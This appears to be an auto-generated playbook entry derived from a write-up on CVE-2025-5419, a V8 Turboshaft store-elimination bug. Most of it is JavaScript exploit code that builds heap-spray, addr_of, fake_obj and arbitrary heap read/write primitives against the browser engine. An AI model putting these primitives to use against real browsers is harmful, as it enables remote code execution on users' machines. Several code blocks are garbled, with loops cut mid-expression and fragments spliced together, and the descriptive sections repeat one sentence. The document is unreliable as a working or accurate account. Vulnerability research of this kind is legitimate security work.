# cve-2025-5419 - A Ghost in Turboshaft’s Store Elimination

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DC9D2EF6F2C9BC20`
> Repository: Serotav/Writeups
> Original path: v8/cve-2025-5419.md
> Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/cve-2025-5419.md#a-ghost-in-turboshafts-store-elimination
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Now we want to turn this stale heap read into the usual V8 exploitation primitives, the general idea is to shape the heap so that the uninitialized slot contains stale data that we control.

## Concept

Now we want to turn this stale heap read into the usual V8 exploitation primitives, the general idea is to shape the heap so that the uninitialized slot contains stale data that we control.

## Objective

Apply the documented A Ghost in Turboshaft’s Store Elimination technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- This is my personal take at the cve CVE-2025-5419, a bug in the store-store elimination phase of the turboshaft compiler that leads to rce.
- A Ghost in Turboshaft’s Store Elimination
- Now we want to turn this stale heap read into the usual V8 exploitation primitives, the general idea is to shape the heap so that the uninitialized slot contains stale data that we
- Exploitation

## Tools

file

## Phases

### analysis: Recognize Exploitation

Now we want to turn this stale heap read into the usual V8 exploitation primitives, the general idea is to shape the heap so that the uninitialized slot contains stale data that we control.

### exploitation: Exploitation

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

```js
const OBJ_COUNT = ((MIB + 135) / 136) | 0;
function spray_obj(target) {
  let spray = [];
  for (let i = 0; i > 32n;
    if (!Object.is(leak, 1.1) && lo == hi && (lo & 1n) == 1n && lo !== reject0 && lo !== reject1) return lo;
  }
  throw "addr_of failed";
}
```

### analysis: Exploitation (implementation 2)

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

```js
function spray_dbl(addr) {
  let spray = [];
  let v = i2f((addr << 32n) | addr);
  for (let i = 0; i < DBL_COUNT; i++) spray[i] = [v, v, v, v];
  return spray;
}

function _fake() {
  i = "2";
  let a = [dummy, dummy, dummy, dummy, dummy, dummy, dummy, dummy];
  a[2] = a[i];
  let x = a[2];

  a = [dummy, dummy, dummy, dummy, dummy, dummy, dummy, dummy];
  a[2] = a[i];
  x = a[2];

  return x;
}

function fake_obj(addr) {
  spray_dbl(addr);
  return _fake();
}
```

### analysis: Exploitation (implementation 3)

Apply the documented exploitation technique with challenge-specific parameters and inspect the result.

```js
var f64 = new Float64Array(1);
var bigUint64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
function hex(i) { return i.toString(16).padStart(8, "0"); }
function i2f(i) { bigUint64[0] = i; return f64[0]; }
function f2i(i) { f64[0] = i; return bigUint64[0]; }
function u2f(low, high) { u32[0] = high; u32[1] = low; return f64[0]; }
//scavenge
function gc_minor() { let arr = new Array(0x10000); for(let i = 0; i > 32n;
    if (!Object.is(leak, 1.1) && lo == hi && (lo & 1n) == 1n && lo !== reject0 && lo !== reject1) return lo;
  }
  throw "addr_of failed";
}

function _fake() {
  i = "2";
  let a = [dummy, dummy, dummy, dummy, dummy, dummy, dummy, dummy];
  a[2] = a[i];

  a = [dummy, dummy, dummy, dummy, dummy, dummy, dummy, dummy];
  a[2] = a[i];

  return a[2];
}

function fake_obj(addr) {
  spray_dbl(addr);
  return _fake();
}

let rw_fake;

function make_rw(victim_addr_n, container0) {
  let fake;
  let tries = 0;

  for (; tries < 64; tries++) {
    // here we expect fake obj to be an array with our controlled len
    // sanity: fake.elements points to the container's LO elements backing store
    fake = fake_obj(LO_FAKE_ADDR);
    if (Array.isArray(fake) && fake.length === 0x100) {
      if (Object.is(fake[0], container0)) break;
    }
    fake = null;
  }

  if (tries === 64) throw "fake_obj failed";

  container[1] = u2f(LEN, victim_addr_n);
  rw_fake = fake;
  rw_fake[0] = u2f(0x8, LO_ELEMENTS_LOW);
  return tries;
}

function heap_read(addr) {
  rw_fake[0] = u2f(0x8, Number(addr));
  let value = f2i(victim[0]);
  rw_fake[0] = u2f(0x8, LO_ELEMENTS_LOW);
  return value;
}

function heap_write(addr, target) {
  rw_fake[0] = u2f(0x8, Number(addr));
  victim[0] = i2f(target);
  rw_fake[0] = u2f(0x8, LO_ELEMENTS_LOW);
}

let container = new Array(L
```

## Source

- Repository: `Serotav/Writeups`
- Path: `v8/cve-2025-5419.md`
- Commit: `0c3be320dd47fb3351ed3682be93ef15836890bc`
- URL: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/cve-2025-5419.md#a-ghost-in-turboshafts-store-elimination
- Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/cve-2025-5419.md
- Source: https://github.com/Serotav/Writeups/blob/0c3be320dd47fb3351ed3682be93ef15836890bc/v8/cve-2025-5419.md#exploitation

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
